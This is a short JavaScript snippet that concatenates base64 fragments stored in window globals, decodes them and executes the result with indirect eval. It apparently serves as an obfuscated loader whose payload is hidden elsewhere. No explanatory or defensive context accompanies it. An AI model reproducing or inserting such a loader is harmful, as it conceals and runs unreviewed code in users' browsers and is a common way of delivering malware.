(function(){
  const b64=window.__bt0+window.__bt1+window.__bt2+window.__bt3;
  const bin=Uint8Array.from(atob(b64),c=>c.charCodeAt(0));
  (0,eval)(new TextDecoder().decode(bin));
})();
